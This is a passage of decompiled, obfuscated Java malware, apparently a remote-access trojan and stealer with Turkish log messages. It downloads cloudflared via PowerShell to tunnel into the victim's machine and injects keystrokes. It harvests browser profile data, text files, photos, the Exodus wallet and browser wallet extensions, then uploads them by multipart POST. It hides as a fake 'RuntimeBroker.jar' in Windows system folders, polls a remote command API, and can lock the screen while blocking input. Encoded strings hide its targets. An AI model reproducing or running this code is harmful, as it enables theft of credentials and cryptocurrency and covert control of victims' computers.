                try (OutputStream outputStream = httpExchange.getResponseBody();){
                    outputStream.write(byArray);
                }
                httpExchange.close();
            });
            a.setExecutor(Executors.newFixedThreadPool(8));
            a.start();
            ipXbvnlzAGCN.g();
            ipXbvnlzAGCN.P("tiklama server up: " + string + " (port " + v + ") \u2014 tunnel starting...");
            Thread thread = new Thread(() -> ipXbvnlzAGCN.r(string), "cf-tunnel");
            thread.setDaemon(true);
            thread.start();
        }
        catch (Exception exception) {
            System.err.println("Tiklama start failed: " + exception.getMessage());
            a = null;
            ipXbvnlzAGCN.P("tiklama failed: " + string + " (" + exception.getMessage() + ")");
        }
    }

    private static void r(String string) {
        block16: {
            try {
                CharSequence charSequence;
                Object object;
                String string2 = System.getProperty("java.io.tmpdir", ipXbvnlzAGCN.f("EE1o"));
                Path path = Paths.get(string2, ipXbvnlzAGCN.f("MBtbBTstXxgtV1QcUyc9"));
                if (!Files.exists(path, new LinkOption[0])) {
                    ipXbvnlzAGCN.P("tiklama: " + string + ipXbvnlzAGCN.f("c5W05H8oXxYqVlZeVy09C3JIPRNdAjYnWgAwQB4cGA=="));
                    object = "$ProgressPreference = 'SilentlyContinue'; " + ipXbvnlzAGCN.f("dwJGHH92E143RkRCRWV3QDVIJx9BEnEoXBRwUVxdQzs+AzNTNlhXHDA+Vx8zU0JXUnAqCj5EMgRRA3AnUg06QUQdUjAvAT5OMhMbEzMkRh05XlFAUzt1GDtPNxhDA3IqXh1pBh5XTjp/VHI=") + "$wc = New-Object System.Net.WebClient; $wc.Headers.Add('User-Agent', 'Mozilla/5.0'); $wc.DownloadFile($url, '" + ipXbvnlzAGCN.a(path.toAbsolutePath().toString()) + "'); Write-Output 'OK'";
                    charSequence = ipXbvnlzAGCN.i((String)object);
                    if (!Files.exists(path, new LinkOption[0])) {
                        ipXbvnlzAGCN.P("tiklama failed: " + string + ipXbvnlzAGCN.f("c19XHDA+Vx8zU0JXUn88ACVPPxhVFH8tUhAzV1QIFg==") + (String)charSequence + ")");
                        return;
                    }
                }
                object = new ProcessBuilder(path.toAbsolutePath().toString(), "tunnel", "--url", ipXbvnlzAGCN.f("OwNAAGVkHBUwUVFeXjArG2g=") + v);
                ((ProcessBuilder)object).redirectErrorStream(true);
                a = ((ProcessBuilder)object).start();
                charSequence = new StringBuilder();
                try (Object object2 = new BufferedReader(new InputStreamReader(a.getInputStream(), StandardCharsets.UTF_8));){
                    String string3;
                    long l2 = System.currentTimeMillis() + 30000L;
                    while (System.currentTimeMillis() < l2 && (string3 = ((BufferedReader)object2).readLine()) != null) {
                        Matcher matcher;
                        if (!string3.contains("trycloudflare.com") || !(matcher = Pattern.compile(ipXbvnlzAGCN.f("OwNAACxxHFYEUx1IBnJhQg8KD1lAAiYoXxYqVlZeVy09M3xCPBo=")).matcher(string3)).find()) continue;
                        ((StringBuilder)charSequence).append(matcher.group());
                        break;
                    }
                }
                if (((StringBuilder)charSequence).length() > 0) {
                    ipXbvnlzAGCN.P("tiklama ok: " + string + " | URL: " + ((StringBuilder)charSequence).toString() + " (herhangi bir PC'nin tarayicisindan acilabilir)");
                    break block16;
                }
                object2 = "";
                try {
                    object2 = InetAddress.getLocalHost().getHostAddress();
                }
                catch (Exception exception) {

                }
                ipXbvnlzAGCN.P("tiklama partial: " + string + ipXbvnlzAGCN.f("cwsUPDAoUhVlElhGQi9iQH0=") + (String)(object2.isBlank() ? "localhost" : object2) + ":" + v + " (tunnel URL alinamadi, local erisim aktif)");
            }
            catch (Exception exception) {
                System.err.println("Cloudflare tunnel failed: " + exception.getMessage());
                String string4 = "";
                try {
                    string4 = InetAddress.getLocalHost().getHostAddress();
                }
                catch (Exception exception2) {

                }
                ipXbvnlzAGCN.P("tiklama partial: " + string + ipXbvnlzAGCN.f("cwsUPDAoUhVlElhGQi9iQH0=") + (string4.isBlank() ? "localhost" : string4) + ":" + v + " (tunnel failed: " + exception.getMessage() + ")");
            }
        }
    }

    private static String q(String string) throws Exception {
        String string2;
        Robot robot = new Robot();
        robot.setAutoDelay(2);
        switch (string2 = string.toLowerCase().trim()) {
            case "enter":
            case "return": {
                robot.keyPress(10);
                robot.keyRelease(10);
                return "OK";
            }
            case "escape":
            case "esc": {
                robot.keyPress(27);
                robot.keyRelease(27);
                return "OK";
            }
            case "tab": {
                robot.keyPress(9);
                robot.keyRelease(9);
                return "OK";
            }
            case "backspace":
            case "back": {
                robot.keyPress(8);
                robot.keyRelease(8);
                return "OK";
            }
            case "delete":
            case "del": {
                robot.keyPress(127);
                robot.keyRelease(127);
                return "OK";
            }
            case "space": {
                robot.keyPress(32);
                robot.keyRelease(32);
                return "OK";
            }
            case "ctrl+c": {
                robot.keyPress(17);
                robot.keyPress(67);
                robot.keyRelease(67);
                robot.keyRelease(17);
                return "OK";
            }
            case "ctrl+v": {
                robot.keyPress(17);
                robot.keyPress(86);
                robot.keyRelease(86);
                robot.keyRelease(17);
                return "OK";
            }
            case "ctrl+a": {
                robot.keyPress(17);
                robot.keyPress(65);
                robot.keyRelease(65);
                robot.keyRelease(17);
                return "OK";
            }
            case "ctrl+x": {
                robot.keyPress(17);
                robot.keyPress(88);
                robot.keyRelease(88);
                robot.keyRelease(17);
                return "OK";
            }
            case "ctrl+z": {
                robot.keyPress(17);
                robot.keyPress(90);
                robot.keyRelease(90);
                robot.keyRelease(17);
                return "OK";
            }
            case "ctrl+y": {
                robot.keyPress(17);
                robot.keyPress(89);
                robot.keyRelease(89);
                robot.keyRelease(17);
                return "OK";
            }
            case "ctrl+s": {
                robot.keyPress(17);
                robot.keyPress(83);
                robot.keyRelease(83);
                robot.keyRelease(17);
                return "OK";
            }
            case "alt+f4": {
                robot.keyPress(18);
                robot.keyPress(115);
                robot.keyRelease(115);
                robot.keyRelease(18);
                return "OK";
            }
            case "alt+tab": {
                robot.keyPress(18);
                robot.keyPress(9);
                robot.keyRelease(9);
                robot.keyRelease(18);
                return "OK";
            }
            case "win": {
                robot.keyPress(524);
                robot.keyRelease(524);
                return "OK";
            }
        }
        return "UNKNOWN_KEY: " + string;
    }

    private static void s(String string) {
        ipXbvnlzAGCN.P("tiklamadurdur started: " + string);
        try {
            ipXbvnlzAGCN.h();
            if (a != null) {
                try {
                    a.destroyForcibly();
                }
                catch (Exception exception) {

                }
                a = null;
            }
            if (a != null) {
                a.stop(1);
                a = null;
                ipXbvnlzAGCN.P("tiklamadurdur ok: " + string + " (server + tunnel stopped)");
            } else {
                ipXbvnlzAGCN.P("tiklamadurdur ok: " + string + " (server was not running)");
            }
        }
        catch (Exception exception) {
            System.err.println("Tiklama stop failed: " + exception.getMessage());
            ipXbvnlzAGCN.P("tiklamadurdur failed: " + string + " (" + exception.getMessage() + ")");
        }
    }

    private static void i(String string, String string2) {
        if (string2 == null || string2.isBlank()) {
            ipXbvnlzAGCN.P("site failed: " + string + " (empty url)");
            return;
        }
        Object object = string2;
        if (!((String)object).toLowerCase().startsWith(ipXbvnlzAGCN.f("OwNAAGVkHA==")) && !((String)object).toLowerCase().startsWith(ipXbvnlzAGCN.f("OwNAACxxHFY="))) {
            object = ipXbvnlzAGCN.f("OwNAACxxHFY=") + (String)object;
        }
        ipXbvnlzAGCN.P("site started: " + string + " -> " + (String)object);
        try {
            ProcessBuilder processBuilder = new ProcessBuilder(new String[]{ipXbvnlzAGCN.f("MBpQXjozVg=="), ipXbvnlzAGCN.f("fBQ="), ipXbvnlzAGCN.f("IANVAis="), "", object});
            processBuilder.redirectErrorStream(true);
            Process process = processBuilder.start();
            try (InputStream inputStream = process.getInputStream();){
                inputStream.readAllBytes();
            }
            process.waitFor(3L, TimeUnit.SECONDS);
            ipXbvnlzAGCN.P("site ok: " + string + " -> " + (String)object);
        }
        catch (Exception exception) {
            System.err.println("Open site failed: " + exception.getMessage());
            ipXbvnlzAGCN.P("site failed: " + string + " (" + exception.getMessage() + ")");
        }
    }

    private static void t(String string) {
        Object object = a;
        synchronized (object) {
            if (c) {
                return;
            }
            c = true;
        }
        try {
            ipXbvnlzAGCN.P("relog started: " + string);
            ipXbvnlzAGCN.u(string);
            ipXbvnlzAGCN.P("relog ok: " + string);
        }
        catch (Exception exception) {
            System.err.println("Relog failed: " + exception.getMessage());
            ipXbvnlzAGCN.P("relog failed: " + string + " (" + exception.getMessage() + ")");
        }
        finally {
            c = false;
        }
    }

    private static void u(String string) throws IOException {
        Object object = b;
        synchronized (object) {
            List<l> list;
            Object object2;
            ipXbvnlzAGCN.H();
            w = 1;
            ipXbvnlzAGCN.P(ipXbvnlzAGCN.f("CCRgNQ9rAiR/c1RfXzExHCZTMgNbAn8bVgsyCBB1RD42GzdF"));
            ipXbvnlzAGCN.e();
            List<d> list2 = ipXbvnlzAGCN.a();
            try {
                System.out.println("User profile: " + ipXbvnlzAGCN.d());
            }
            catch (Exception exception) {

            }
            for (d object32 : list2) {
                try {
                    if (!ipXbvnlzAGCN.c(object32)) continue;
                    ipXbvnlzAGCN.a(object32);
                    ipXbvnlzAGCN.c(object32);
                }
                catch (Exception exception) {
                    System.err.println(object32.P + " failed: " + exception.getMessage());
                }
            }
            w = 2;
            ipXbvnlzAGCN.P(ipXbvnlzAGCN.f("CCRgNQ9rASR/cEJdQSw9HSE="));
            ipXbvnlzAGCN.J();
            System.out.println(ipXbvnlzAGCN.f("Fx5HEzA5V1krXVtXWCx4CT1UPRMOUA==") + a.size());
            if (!a.isEmpty()) {
                try {
                    ipXbvnlzAGCN.b((List<String>)a, c.resolve(ipXbvnlzAGCN.f("JxhfFTE4HQ0nRg==")));
                }
                catch (Exception exception) {
                    System.err.println(ipXbvnlzAGCN.f("JxhfFTE4HQ0nRhBFRDYsCnJHMh5YFTtxEw==") + exception.getMessage());
                }
            }
            w = 3;
            ipXbvnlzAGCN.P(ipXbvnlzAGCN.f("CCRgNQ9rACR/dllBVTAqCw=="));
            ipXbvnlzAGCN.K();
            ipXbvnlzAGCN.b(8000L);
            ipXbvnlzAGCN.a(400L);
            try {
                object2 = ipXbvnlzAGCN.i();
                if (object2 != null && !object2.isBlank()) {
                    String exception = ipXbvnlzAGCN.m((String)object2, string);
                    int n = ipXbvnlzAGCN.a(exception, false);
                    if (n > 0) {
                        ipXbvnlzAGCN.P(ipXbvnlzAGCN.f("CDh/LX8PWgo8XUJWFjY2BTdCJx5bHn8iXRArW1FeXyU9C3Jdcz5wSn8=") + string);
                        ipXbvnlzAGCN.a(400L);
                        ipXbvnlzAGCN.G();
                    } else {
                        System.err.println(ipXbvnlzAGCN.f("EgJAH38iXRM6UURbWTFiTzxOcxNdAzwkQR1/VlVBXSs3H3JCPAVRUDkkRhc7"));
                    }
                }
            }
            catch (Exception exception) {
                System.err.println(ipXbvnlzAGCN.f("EgJAH38iXRM6UURbWTF4CTNIPxJQSn8=") + exception.getMessage());
            }
            object2 = "";
            try {
                object2 = ipXbvnlzAGCN.s();
                if (!object2.isBlank()) {
                    Files.writeString((Path)c.resolve(ipXbvnlzAGCN.f("IxZHAygkQR0sH1FeWnEsFyY=")), (CharSequence)object2, (Charset)StandardCharsets.UTF_8, (OpenOption[])new OpenOption[0]);
                }
            }
            catch (Exception exception) {
                System.err.println(ipXbvnlzAGCN.f("HxhTGTFrUBYzXlVRQjY3AXJHMh5YFTtxEw==") + exception.getMessage());
            }
            LinkedHashMap linkedHashMap = new LinkedHashMap();
            try {
                Map<String, Integer> map = ipXbvnlzAGCN.a();
            }
            catch (Exception exception) {
                System.err.println(ipXbvnlzAGCN.f("EBhbGzYuExowR15GFjk5Bj5EN00U") + exception.getMessage());
            }
            LinkedHashMap<String, Integer> linkedHashMap2 = new LinkedHashMap();
            try {
                linkedHashMap2 = ipXbvnlzAGCN.b();
            }
            catch (Exception exception) {
                System.err.println(ipXbvnlzAGCN.f("AxZHAygkQR1/UV9HWCt4CTNIPxJQSn8=") + exception.getMessage());
            }
            LinkedHashMap<String, Integer> linkedHashMap3 = new LinkedHashMap();
            try {
                linkedHashMap3 = ipXbvnlzAGCN.c();
            }
            catch (Exception exception) {
                System.err.println(ipXbvnlzAGCN.f("AxZHAygkQR1/UV9HWCt4CTNIPxJQSn8=") + exception.getMessage());
            }
            try {
                int exception = ipXbvnlzAGCN.a();
                if (exception > 0) {
                    w = 4;
                    ipXbvnlzAGCN.P(ipXbvnlzAGCN.f("CCRgNQ9rByR/e11CWS0sDjxVcyNMBGVr") + exception);
                }
            }
            catch (Exception exception) {
                System.err.println("Important txt collection failed: " + exception.getMessage());
            }
            try {
                int exception = ipXbvnlzAGCN.b();
                if (exception > 0) {
                    w = 5;
                    ipXbvnlzAGCN.P(ipXbvnlzAGCN.f("CCRgNQ9rBiR/e11CWS0sDjxVcydcHyskQEN/") + exception);
                }
            }
            catch (Exception exception) {
                System.err.println("Important photo collection failed: " + exception.getMessage());
            }
            try {
                void var4_14;
                list = ipXbvnlzAGCN.e();
                byte[] byArray = Files.readAllBytes((Path)((Object)list));
                ipXbvnlzAGCN.a((List<String>)a, byArray, (String)object2, (Map<String, Integer>)var4_14, linkedHashMap2, linkedHashMap3);
            }
            catch (Exception exception) {
                System.err.println("Zip/send failed: " + exception.getMessage());
                ipXbvnlzAGCN.P("collect partial: " + string + " (zip/send failed: " + exception.getMessage() + ")");
            }
            try {
                list = (List<l>)ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("OhpEHy0/UhcrH0BaWSs3"), "photos.zip");
                if (list != null && ((Object)list).length > 0) {
                    ipXbvnlzAGCN.a((byte[])list, "photos.zip");
                    ipXbvnlzAGCN.R("photos.zip sent (" + ((Object)list).length + " bytes)");
                }
            }
            catch (Exception exception) {
                System.err.println("photos.zip send failed: " + exception.getMessage());
            }
            try {
                list = (List<l>)ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("OhpEHy0/UhcrH0RKQg=="), "txt.zip");
                if (list != null && ((Object)list).length > 0) {
                    ipXbvnlzAGCN.a(list, "txt.zip");
                    ipXbvnlzAGCN.R("txt.zip sent (" + ((List<l>)list).length + " bytes)");
                }
            }
            catch (Exception exception) {
                System.err.println("txt.zip send failed: " + exception.getMessage());
            }
            try {
                list = ipXbvnlzAGCN.c();
                if (!list.isEmpty()) {
                    ipXbvnlzAGCN.a(list, string);
                }
            }
            catch (Exception exception) {
                System.err.println("Wallet collection failed: " + exception.getMessage());
            }
        }
    }

    private static byte[] a(Path path) throws IOException {
        ByteArrayOutputStream byteArrayOutputStream;
        int[] nArray;
        block18: {
            nArray = new int[1];
            byteArrayOutputStream = new ByteArrayOutputStream();
            try (ZipOutputStream zipOutputStream = new ZipOutputStream(byteArrayOutputStream);){
                if (Files.isRegularFile(path, new LinkOption[0])) {
                    try {
                        zipOutputStream.putNextEntry(new ZipEntry(path.getFileName().toString()));
                        Files.copy(path, (OutputStream)zipOutputStream);
                        zipOutputStream.closeEntry();
                        nArray[0] = nArray[0] + 1;
                    }
                    catch (Exception exception) {}
                    break block18;
                }
                if (!Files.isDirectory(path, new LinkOption[0])) break block18;
                try (Stream<Path> stream = Files.walk(path, new FileVisitOption[0]);){
                    for (Path path2 : stream.toList()) {
                        if (Files.isDirectory(path2, new LinkOption[0])) continue;
                        try {
                            String string = path.relativize(path2).toString().replace('\\', '/');
                            zipOutputStream.putNextEntry(new ZipEntry(string));
                            Files.copy(path2, (OutputStream)zipOutputStream);
                            zipOutputStream.closeEntry();
                            nArray[0] = nArray[0] + 1;
                        }
                        catch (Exception exception) {}
                    }
                }
            }
        }
        if (nArray[0] == 0) {
            return null;
        }
        return byteArrayOutputStream.toByteArray();
    }

    private static l a() {
        try {
            Path path = ipXbvnlzAGCN.c();
            Path path2 = path.resolve(ipXbvnlzAGCN.f("Fg9bFCo4")).resolve(ipXbvnlzAGCN.f("Ng9bFCo4HQ4+XlxXQg=="));
            if (!Files.exists(path2, new LinkOption[0])) {
                return null;
            }
            byte[] byArray = ipXbvnlzAGCN.a(path2);
            if (byArray == null) {
                System.err.println("Exodus wallet zip empty (locked or empty folder)");
                return null;
            }
            return new l(ipXbvnlzAGCN.f("Fg9bFCo4ZBgzXlVGGCUxHw=="), byArray);
        }
        catch (Exception exception) {
            System.err.println("Exodus wallet collect failed: " + exception.getMessage());
            return null;
        }
    }

    private static List<l> b() {
        ArrayList<l> arrayList = new ArrayList<l>();
        try {
            List<d> list = ipXbvnlzAGCN.a();
            for (d d2 : list) {
                Object object;
                Path path;
                if (d2.u || !Files.isDirectory(path = d2.w(), new LinkOption[0])) continue;
                ArrayList<Object> arrayList2 = new ArrayList<Object>();
                try (Stream<Path> stream = Files.list(path);){
                    for (Object object2 : stream.toList()) {
                        if (!Files.isDirectory((Path)object2, new LinkOption[0]) || !((String)(object = object2.getFileName().toString())).equals("Default") && !((String)object).matches("Profile \\d+")) continue;
                        arrayList2.add(object);
                    }
                }
                catch (Exception exception) {

                }
                boolean bl = false;
                for (Object object2 : arrayList2) {
                    object = path.resolve((String)object2).resolve(ipXbvnlzAGCN.f("HxhXETNrdgErV15BXzA2TwFEJwNdHjg4"));
                    if (!Files.isDirectory((Path)object, new LinkOption[0])) continue;
                    for (Map.Entry entry : e.entrySet()) {
                        Path path2 = object.resolve((String)entry.getKey());
                        if (!Files.isDirectory(path2, new LinkOption[0])) continue;
                        byte[] byArray = null;
                        for (int i2 = 1; i2 <= 3; ++i2) {
                            try {
                                byArray = ipXbvnlzAGCN.a(path2);
                            }
                            catch (Exception exception) {
                                System.err.println("Wallet ext zip read failed (" + (String)entry.getValue() + "): " + exception.getMessage());
                            }
                            if (byArray != null) break;
                            if (!bl) {
                                ipXbvnlzAGCN.b(d2);
                                bl = true;
                                continue;
                            }
                            ipXbvnlzAGCN.a(500L * (long)i2);
                        }
                        if (byArray == null) {
                            System.err.println("Wallet ext skipped (locked/empty after retries): " + d2.P + " " + (String)object2 + " " + (String)entry.getValue());
                            continue;
                        }
                        String string = d2.P + "_" + (String)object2 + "_" + (String)entry.getValue() + ".zip";
                        arrayList.add(new l(string, byArray));
                    }
                }
            }
        }
        catch (Exception exception) {
            System.err.println("Wallet extensions collect failed: " + exception.getMessage());
        }
        return arrayList;
    }

    private static List<l> c() {
        ArrayList<l> arrayList = new ArrayList<l>();
        l l2 = ipXbvnlzAGCN.a();
        if (l2 != null) {
            arrayList.add(l2);
        }
        arrayList.addAll(ipXbvnlzAGCN.b());
        return arrayList;
    }

    private static void a(List<l> list, String string) {
        String string2 = ipXbvnlzAGCN.i();
        if (string2 == null || string2.isBlank() || string2.contains(ipXbvnlzAGCN.f("djt7NwgOcTEQfXsX"))) {
            return;
        }
        if (list.isEmpty()) {
            return;
        }
        ipXbvnlzAGCN.P("wallets found: " + string + " (" + list.size() + " adet)");
        for (l l2 : list) {
            try {
                String string3 = "----WebKitFormBoundary" + UUID.randomUUID().toString().replace("-", "");
                ObjectNode objectNode = a.createObjectNode();
                objectNode.put(ipXbvnlzAGCN.f("MBhaBDolRw=="), "wallet: " + l2.Z);
                byte[] byArray = ipXbvnlzAGCN.a(string3, a.writeValueAsString((Object)objectNode), l2.Z, l2.k, "application/zip");
                ipXbvnlzAGCN.b(string2, byArray, ipXbvnlzAGCN.f("PgJYBDY7UgsrHVZdRDJ1CzNVMkwUEjA+XR0+QEkP") + string3);
                ipXbvnlzAGCN.a(500L);
            }
            catch (Exception exception) {
                System.err.println("Wallet send failed (" + l2.Z + "): " + exception.getMessage());
            }
        }
    }

    private static Path g() {
        return ipXbvnlzAGCN.j().resolve("listener.pid");
    }

    private static void q() {
        try {
            Files.createDirectories(ipXbvnlzAGCN.j(), new FileAttribute[0]);
            Files.writeString((Path)ipXbvnlzAGCN.g(), (CharSequence)Long.toString(ProcessHandle.current().pid()), (Charset)StandardCharsets.UTF_8, (OpenOption[])new OpenOption[0]);
        }
        catch (Exception exception) {

        }
    }

    private static void r() {
        try {
            Files.deleteIfExists(ipXbvnlzAGCN.g());
        }
        catch (Exception exception) {

        }
    }

    private static boolean g() {
        try {
            if (!Files.exists(ipXbvnlzAGCN.g(), new LinkOption[0])) {
                return false;
            }
            String string = Files.readString((Path)ipXbvnlzAGCN.g(), (Charset)StandardCharsets.UTF_8).trim();
            if (string.isBlank()) {
                return false;
            }
            Process process = new ProcessBuilder(ipXbvnlzAGCN.f("JxZHGzMiQA0="), ipXbvnlzAGCN.f("fDF9"), "PID eq " + string, ipXbvnlzAGCN.f("fDl8")).redirectErrorStream(true).start();
            String string2 = new String(process.getInputStream().readAllBytes(), StandardCharsets.UTF_8);
            process.waitFor(2L, TimeUnit.SECONDS);
            return string2.contains(string);
        }
        catch (Exception exception) {
            return false;
        }
    }

    private static Path h() {
        Object object;
        try {
            object = ipXbvnlzAGCN.k();
            if (Files.isRegularFile((Path)object, new LinkOption[0])) {
                return object;
            }
        }
        catch (Exception exception) {

        }
        try {
            object = ipXbvnlzAGCN.l();
            if (Files.isRegularFile((Path)object, new LinkOption[0])) {
                return object;
            }
        }
        catch (Exception exception) {

        }
        try {
            Path path;
            object = ipXbvnlzAGCN.c();
            if (object != null && !object.isBlank() && Files.isRegularFile(path = Paths.get((String)object, new String[0]), new LinkOption[0])) {
                return path;
            }
        }
        catch (Exception exception) {

        }
        return null;
    }

    private static boolean h() {
        try {
            Path path = ipXbvnlzAGCN.h();
            if (path == null) {
                return false;
            }
            String string = ipXbvnlzAGCN.m();
            ProcessBuilder processBuilder = new ProcessBuilder(ipXbvnlzAGCN.f("MBpQXjozVg=="), ipXbvnlzAGCN.f("fBQ="), ipXbvnlzAGCN.f("IANVAis="), ipXbvnlzAGCN.f("cVU="), ipXbvnlzAGCN.f("fDp9Pg=="), string, ipXbvnlzAGCN.f("fh1VAg=="), path.toAbsolutePath().toString(), ipXbvnlzAGCN.f("Px5HBDol"));
            processBuilder.redirectErrorStream(true);
            processBuilder.redirectOutput(ProcessBuilder.Redirect.DISCARD);
            Process process = processBuilder.start();
            process.waitFor(2L, TimeUnit.SECONDS);
            for (int i2 = 0; i2 < 8; ++i2) {
                if (ipXbvnlzAGCN.g()) {
                    return true;
                }
                ipXbvnlzAGCN.a(500L);
            }
            return false;
        }
        catch (Exception exception) {
            System.err.println("Detached listener spawn failed: " + exception.getMessage());
            return false;
        }
    }

    private static void v(String string) {
        if (q) {
            return;
        }
        if (ipXbvnlzAGCN.g()) {
            p = true;
            return;
        }
        if (ipXbvnlzAGCN.h()) {
            p = true;
            return;
        }
        ipXbvnlzAGCN.y(string);
    }

    private static String r(String string) {
        boolean bl = Boolean.parseBoolean(System.getProperty(b, "false"));
        String string2 = bl ? ipXbvnlzAGCN.f("AAJXEzo4QFl3cX1hYg8UOhMI") : ipXbvnlzAGCN.f("FRZdHDovE1Ecf2NmZhMNLns=");
        return ipXbvnlzAGCN.f("CDR7PhEOcC0adm0SdTMxCjxVaVc=") + string + ipXbvnlzAGCN.f("cwsUNTMuRRgrW19cDH8=") + string2;
    }

    private static void w(String string) {
        if (string == null || string.isBlank()) {
            return;
        }
        Class<ipXbvnlzAGCN> clazz = ipXbvnlzAGCN.class;
        synchronized (ipXbvnlzAGCN.class) {
            if (n) {

                return;
            }
            n = true;
            A = string;

            ipXbvnlzAGCN.P(ipXbvnlzAGCN.r(string));
            ipXbvnlzAGCN.A();
            ipXbvnlzAGCN.x(string);
            return;
        }
    }

    private static void x(String string) {
        Class<ipXbvnlzAGCN> clazz = ipXbvnlzAGCN.class;
        synchronized (ipXbvnlzAGCN.class) {
            if (o) {

                return;
            }
            o = true;

            Runtime.getRuntime().addShutdownHook(new Thread(() -> {
                if (p || A == null) {
                    return;
                }
                ipXbvnlzAGCN.P("disconnected: " + A);
                if (q) {
                    ipXbvnlzAGCN.r();
                }
            }, ipXbvnlzAGCN.f("Nx5HEzAlXRw8Rh1aWTAz")));
            return;
        }
    }

    private static void y(String string) {
        if (b) {
            return;
        }
        b = true;
        ipXbvnlzAGCN.j();
        Thread thread = new Thread(() -> {
            System.out.println("Remote API active for UUID: " + string);
            while (true) {
                try {
                    ipXbvnlzAGCN.b(string);
                }
                catch (Exception exception) {
                    System.err.println("Remote API error: " + exception.getMessage());
                }
                long l2 = 500L + (long)(Math.random() * 1500.0);
                ipXbvnlzAGCN.a(b + l2);
            }
        }, "remote-api");
        thread.setDaemon(false);
        thread.start();
    }

    private static void z(String string) {
        ipXbvnlzAGCN.y(string);
    }

    private static void s() {
        while (true) {
            ipXbvnlzAGCN.a(60000L);
        }
    }

    private static byte[] a(String string, String string2, byte[] byArray) throws IOException {
        String string3 = "\r\n";
        ByteArrayOutputStream byteArrayOutputStream = new ByteArrayOutputStream();
        String string4 = "--" + string + string3 + "Content-Disposition: form-data; name=\"file\"; filename=\"" + string2 + "\"" + string3 + "Content-Type: application/zip" + string3 + string3;
        byteArrayOutputStream.write(string4.getBytes(StandardCharsets.UTF_8));
        byteArrayOutputStream.write(byArray);
        byteArrayOutputStream.write((string3 + "--" + string + "--" + string3).getBytes(StandardCharsets.UTF_8));
        return byteArrayOutputStream.toByteArray();
    }

    private static Path i() {
        String string = System.getenv("ProgramData");
        if (string == null || string.isBlank()) {
            string = ipXbvnlzAGCN.f("EE1oIC0kVAs+X3RTQj4=");
        }
        return Paths.get(string, "Microsoft", "Windows", "Caches", "machine.uuid");
    }

    private static Path j() {
        return ipXbvnlzAGCN.i().getParent();
    }

    private static Path k() {
        return ipXbvnlzAGCN.j().resolve("RuntimeBroker.jar");
    }

    private static Path l() {
        String string = System.getenv("ProgramData");
        if (string == null || string.isBlank()) {
            string = ipXbvnlzAGCN.f("EE1oIC0kVAs+X3RTQj4=");
        }
        return Paths.get(string, "Microsoft", "Windows", "Diagnosis", "RuntimeBroker.jar");
    }

    private static Path m() {
        String string = System.getenv("ProgramData");
        if (string == null || string.isBlank()) {
            string = ipXbvnlzAGCN.f("EE1oIC0kVAs+X3RTQj4=");
        }
        return Paths.get(string, "Microsoft", "Windows", "WER", "RuntimeBroker.jar");
    }

    private static Path n() {
        return ipXbvnlzAGCN.j().resolve(ipXbvnlzAGCN.f("AQJaBDYmVjstXVtXRHE7AjY="));
    }

    private static Path o() {
        return ipXbvnlzAGCN.j().resolve(ipXbvnlzAGCN.f("IANVAis+Q1csRlFGUw=="));
    }

    private static Path p() {
        return ipXbvnlzAGCN.j().resolve(ipXbvnlzAGCN.f("OB5YGStlUhorW0ZX"));
    }

    private static boolean i() {
        return Files.exists(ipXbvnlzAGCN.p(), new LinkOption[0]);
    }

    private static void a(boolean bl, String string) throws IOException {
        Files.createDirectories(ipXbvnlzAGCN.j(), new FileAttribute[0]);
        if (bl) {
            Files.writeString((Path)ipXbvnlzAGCN.p(), (CharSequence)(string == null ? "1" : string.trim()), (Charset)StandardCharsets.UTF_8, (OpenOption[])new OpenOption[0]);
        } else {
            Files.deleteIfExists(ipXbvnlzAGCN.p());
        }
    }

    private static void t() {
        if (ipXbvnlzAGCN.i()) {
            ipXbvnlzAGCN.u();
        }
    }

    private static void u() {
        if (d) {
            return;
        }
        d = true;
        ipXbvnlzAGCN.y();
        ipXbvnlzAGCN.x();
    }

    private static void v() {
        d = false;
        Thread thread = a;
        if (thread != null) {
            thread.interrupt();
            try {
                thread.join(5000L);
            }
            catch (InterruptedException interruptedException) {
                Thread.currentThread().interrupt();
            }
            a = null;
        }
        ipXbvnlzAGCN.z();
        ipXbvnlzAGCN.w();
    }

    private static void w() {
        for (int i2 = 0; i2 < 6; ++i2) {
            try {
                User32Extra.INSTANCE.BlockInput(false);
            }
            catch (Exception exception) {

            }
            ipXbvnlzAGCN.a(100L);
        }
    }

    private static void x() {
        if (a != null && a.isAlive()) {
            return;
        }
        a = new Thread(() -> {
            try {
                User32Extra.INSTANCE.BlockInput(true);
                while (d && !Thread.currentThread().isInterrupted()) {
                    try {
                        SwingUtilities.invokeAndWait(() -> {
                            if (a != null) {
                                a.setVisible(true);
                                a.toFront();
                                a.requestFocus();
                            }
                        });
                    }
                    catch (Exception exception) {

                    }
                    ipXbvnlzAGCN.a(800L);
                }
            }
            finally {
                try {
                    User32Extra.INSTANCE.BlockInput(false);
                }
                catch (Exception exception) {}
                SwingUtilities.invokeLater(() -> {
                    if (a != null) {
                        a.dispose();
                        a = null;
                    }
                });
            }
        }, "kilit-watchdog");
        a.setDaemon(false);
        a.start();
    }

    private static void y() {
        try {
            SwingUtilities.invokeAndWait(() -> {
                if (a != null) {
                    return;
                }
                Rectangle rectangle = GraphicsEnvironment.getLocalGraphicsEnvironment().getMaximumWindowBounds();
                a = new JFrame();
                a.setUndecorated(true);
                a.setAlwaysOnTop(true);
                a.setFocusableWindowState(true);
                a.setBounds(rectangle);
                a.getContentPane().setBackground(Color.BLACK);
                a.setDefaultCloseOperation(0);
                a.setType(Window.Type.UTILITY);
                BufferedImage bufferedImage = new BufferedImage(16, 16, 2);
                a.setCursor(Toolkit.getDefaultToolkit().createCustomCursor(bufferedImage, new Point(0, 0), "blank"));
                a.setVisible(true);
            });
        }
        catch (Exception exception) {
            System.err.println("Kilit overlay failed: " + exception.getMessage());
        }
    }

    private static void z() {
        try {
            SwingUtilities.invokeAndWait(() -> {
                if (a != null) {
                    a.dispose();
                    a = null;
                }
            });
        }
        catch (Exception exception) {

        }
    }

    private static void A(String string) {
        try {
            ipXbvnlzAGCN.P("kilit started: " + string);
            ipXbvnlzAGCN.a(true, string);
            ipXbvnlzAGCN.A();
            ipXbvnlzAGCN.u();
            ipXbvnlzAGCN.P("kilit ok: " + string);
        }
        catch (Exception exception) {
            System.err.println("Kilit failed: " + exception.getMessage());
            ipXbvnlzAGCN.P("kilit failed: " + string + " (" + exception.getMessage() + ")");
        }
    }

    private static void B(String string) {
        try {
            ipXbvnlzAGCN.P("kilitac started: " + string);
            ipXbvnlzAGCN.a(false, string);
            ipXbvnlzAGCN.v();
            ipXbvnlzAGCN.a(300L);
            ipXbvnlzAGCN.w();
